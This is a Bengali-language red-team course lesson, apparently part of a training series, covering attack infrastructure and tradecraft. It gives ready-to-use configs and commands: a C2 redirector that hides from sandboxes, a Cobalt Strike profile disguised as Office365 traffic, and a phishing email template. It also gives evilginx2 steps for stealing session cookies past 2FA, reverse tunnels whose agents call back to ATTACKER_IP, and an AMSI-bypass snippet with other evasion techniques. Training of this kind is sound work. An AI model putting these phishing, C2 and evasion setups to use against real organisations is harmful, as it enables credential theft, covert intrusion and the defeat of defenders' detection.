# ক্লাস ২১: Advanced Red Team Operations — Infrastructure ও Tradecraft 🔴

> **লেভেল:** Elite | **প্রয়োজনীয় জ্ঞান:** C2 framework, Windows/AD, OPSEC

---

## 🎯 এই ক্লাসে যা শিখবেন

- Red Team infrastructure setup
- Cobalt Strike Malleable C2 profiles
- Phishing campaign infrastructure
- Pivoting ও tunneling techniques
- Advanced OPSEC
- MITRE ATT&CK aligned operations

---

## ১. Red Team Infrastructure Architecture

```
Professional Red Team Infrastructure:

[Attacker] ← VPN → [Team Server] ← [Redirectors] → [Victim]
                                   (Apache/Nginx)

Components:
├── Domain Infrastructure
│   ├── Primary domain (clean, aged, categorized)
│   ├── Phishing domain (lookalike)
│   ├── C2 domain (malleable profile)
│   └── File hosting domain (payload delivery)
│
├── Servers
│   ├── Team Server (VPS — not in your country)
│   ├── HTTPS Redirector (Apache mod_rewrite)
│   ├── Phishing Server (GoPhish)
│   └── Mail Server (DKIM/SPF configured)
│
└── Redirector Configuration
    ├── Legitimate traffic pass-through
    ├── Threat intel block (sandbox IPs)
    └── Geofencing (only victim country)
```

---

## ২. Apache mod_rewrite Redirector

```apache
# /etc/apache2/mods-enabled/rewrite.load নিশ্চিত করুন

# /etc/apache2/sites-enabled/redirector.conf:
<VirtualHost *:443>
    SSLEngine on
    SSLCertificateFile /etc/letsencrypt/live/redirector.com/fullchain.pem
    SSLCertificateKeyFile /etc/letsencrypt/live/redirector.com/privkey.pem

    RewriteEngine On

    # ─── Threat Intel / Sandbox Block ────────────────────────
    # Known sandbox/AV scanner IP ranges:
    RewriteCond %{REMOTE_ADDR} ^54\.187\.207\. [OR]
    RewriteCond %{REMOTE_ADDR} ^13\.58\.144\.  [OR]
    RewriteCond %{HTTP_USER_AGENT} "curl|wget|python|nmap|scanner" [NC]
    RewriteRule .* https://microsoft.com/ [L,R=302]  # redirect to benign site

    # ─── Only forward valid C2 traffic ───────────────────────
    # Custom header or specific URI pattern check:
    RewriteCond %{REQUEST_URI} ^/assets/vendor/  [OR]
    RewriteCond %{REQUEST_URI} ^/api/v2/
    RewriteRule ^(.*)$ https://TEAM_SERVER/$1 [P,L]  # ProxyPass to team server

    # ─── Everything else: 404 ─────────────────────────────────
    RewriteRule .* - [L,R=404]

    ProxyPassReverse / https://TEAM_SERVER/
</VirtualHost>
```

---

## ৩. Malleable C2 Profile (Cobalt Strike)

```
# Malleable C2 = traffic looks like legitimate app/service
# Obfuscate Beacon communication as:
# - Office365 traffic
# - GitHub API calls
# - Amazon S3 requests

# Example: Office365-like profile
set sleeptime "30000";  # 30 second sleep
set jitter "20";        # ±20% jitter
set useragent "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:91.0) Gecko/20100101 Firefox/91.0";
set maxdns "255";

http-get {
    set uri "/owa/auth/owaauth.dll";

    client {
        header "Accept" "text/html,application/xhtml+xml";
        header "Accept-Language" "en-US,en;q=0.5";
        header "Accept-Encoding" "gzip, deflate, br";
        header "Cookie" "exchange_auth_token=";
        metadata {
            base64url;
            prepend "exchange_auth_token=";
            header "Cookie";
        }
    }

    server {
        header "Server" "Microsoft-IIS/10.0";
        header "X-Powered-By" "ASP.NET";
        output {
            print;
        }
    }
}
```

---

## ৪. Phishing Campaign

```python
# ─── GoPhish Setup ───────────────────────────────────────
# github.com/gophish/gophish
./gophish &
# Admin panel: https://localhost:3333
# admin / gophish

# ─── Email Template ──────────────────────────────────────
# Realistic IT phishing:
SUBJECT = "Urgent: Password Reset Required — IT Department"
BODY = """
Dear {{.FirstName}},

Our security scan detected your account needs immediate password reset.
Please click the link below to update your password within 24 hours:

[Reset Password]({{.URL}})

Best regards,
IT Security Team
{{.From}}
"""

# ─── Landing Page (clone target login): ──────────────────
# GoPhish → Landing Pages → Import Site → target URL clone
# অথবা evilginx2: reverse proxy → real creds capture!

# ─── evilginx2 (2FA bypass!) ─────────────────────────────
# github.com/kgretzky/evilginx2
# Phishlets: Microsoft 365, Google, LinkedIn, GitHub
./evilginx2 -p phishlets/ -c config/
(config) domain phisher.com
(config) ip YOUR_IP
(phishlets) hostname o365 phish-login.phisher.com
(phishlets) enable o365
(lures) create o365
(lures) get-url 0  # unique phishing URL

# Victim এই URL এ যায় → real Microsoft 365 দেখে
# evilginx: MitM → session cookie চুরি করে!
# 2FA bypass: real cookie গ্রহণ করা হয়!
```

---

## ৫. Pivoting ও Tunneling

```bash
# ─── SSH Tunneling ────────────────────────────────────────
# Local port forward:
ssh -L LOCAL_PORT:INTERNAL_HOST:INTERNAL_PORT user@JUMP_HOST
# → localhost:LOCAL_PORT → INTERNAL_HOST:INTERNAL_PORT (through jump)

# Dynamic SOCKS proxy:
ssh -D 1080 user@JUMP_HOST
# → proxychains দিয়ে সব traffic route করুন:
proxychains nmap -sT INTERNAL_NETWORK

# ─── chisel (HTTP tunnel) ──────────────────────────────────
# Server (attacker):
./chisel server -p 8080 --reverse

# Client (victim):
.\chisel.exe client ATTACKER_IP:8080 R:socks

# → SOCKS proxy on attacker: 127.0.0.1:1080
# proxychains.conf: socks5 127.0.0.1 1080

# ─── ligolo-ng (Layer 3 pivot) ────────────────────────────
# github.com/nicocha30/ligolo-ng — modern, fast pivot tool

# Attacker (proxy):
./proxy -selfcert -laddr 0.0.0.0:11601

# Victim (agent):
./agent -connect ATTACKER_IP:11601 -ignore-cert

# Proxy console:
[Agent] >> start  # tun0 interface তৈরি হবে
# route add 192.168.10.0/24 dev tun0
# → internal network directly accessible!

# ─── ICMP/DNS Tunnel (hardcore evasion) ──────────────────
# ptunnel-ng (ICMP):
ptunnel-ng -p JUMP_HOST -lp 8080 -da INTERNAL -dp 80

# iodine (DNS tunnel):
iodine -f -P password ATTACKER_DNS_SERVER tunnel.your.domain
# → network over DNS!
```

---

## ৬. MITRE ATT&CK Alignment

```
Red Team Operation → ATT&CK Tactics Mapping:

T1566.001 Spearphishing Attachment → Initial Access
T1059.001 PowerShell → Execution
T1055.001 DLL Injection → Defense Evasion/Privilege Esc
T1078.002 Domain Accounts → Persistence
T1543.003 Windows Service → Persistence
T1003.001 LSASS Memory → Credential Access
T1057     Process Discovery → Discovery
T1021.002 SMB → Lateral Movement
T1041     Exfiltration Over C2 → Exfiltration

Operation Planning Template:
├── Phase 1: Reconnaissance (OSINT, target profiling)
├── Phase 2: Initial Access (phishing, external attack surface)
├── Phase 3: Establish Foothold (C2, persistence)
├── Phase 4: Privilege Escalation (local → DA)
├── Phase 5: Lateral Movement (reach objectives)
├── Phase 6: Mission Complete (data access, persistence)
└── Phase 7: Report (findings, remediation)
```

---

## ৭. Detection — Avoid Common TTPs

```powershell
# Blue Team এর common detections এড়ানো:

# ─── PowerShell: Constrained Language Mode বাইপাস ────────
# CLM check: $ExecutionContext.SessionState.LanguageMode
# Bypass: PowerShell v2 (NTL না থাকলে) অথবা .NET directly

# ─── AMSI এড়ানো (PowerShell) ────────────────────────────
# টুকরো টুকরো string:
$a = 'Am'; $b = 'siUtils'
[Ref].Assembly.GetType("System.Management.Automation.$a$b")...

# ─── Beacon Sleep দিন ────────────────────────────────────
# EDR behavioral analysis: unusual network patterns
# Solution: long sleep + jitter
sleep 3600  # 1 hour sleep!
jitter 33   # ±33% random variation

# ─── Living off the Land ─────────────────────────────────
# signed binaries ব্যবহার করুন — LOLBins
# wmic, certutil, mshta, regsvr32

# ─── Process Injection Stealth ───────────────────────────
# Avoid: CreateRemoteThread (heavily monitored)
# Use: QueueUserAPC, NtMapViewOfSection, Fibers

# ─── Parent Process Spoofing ─────────────────────────────
# Create process with fake parent:
STARTUPINFOEX si;
PROCESS_INFORMATION pi;
// InitializeProcThreadAttributeList, UpdateProcThreadAttribute
// PROC_THREAD_ATTRIBUTE_PARENT_PROCESS → Winlogon.exe as parent!
// cmd.exe spawned by Winlogon → looks legitimate!
```

---

## ✅ চেকলিস্ট

- [ ] Red Team infrastructure diagram বুঝি
- [ ] Apache mod_rewrite redirector configure করেছি (lab)
- [ ] GoPhish দিয়ে phishing campaign করেছি
- [ ] evilginx2 concept বুঝি
- [ ] SSH dynamic SOCKS proxy ব্যবহার করেছি
- [ ] chisel দিয়ে tunnel করেছি
- [ ] MITRE ATT&CK framework operation map করতে পারি
- [ ] HackTheBox Pro Labs (RastaLabs/Offshore) শুরু করেছি

---

[⬅️ Class 20: AD Persistence](class-20.md) | [🏠 হোম](README.md) | [➡️ Class 22: OSINT Mastery](class-22.md)
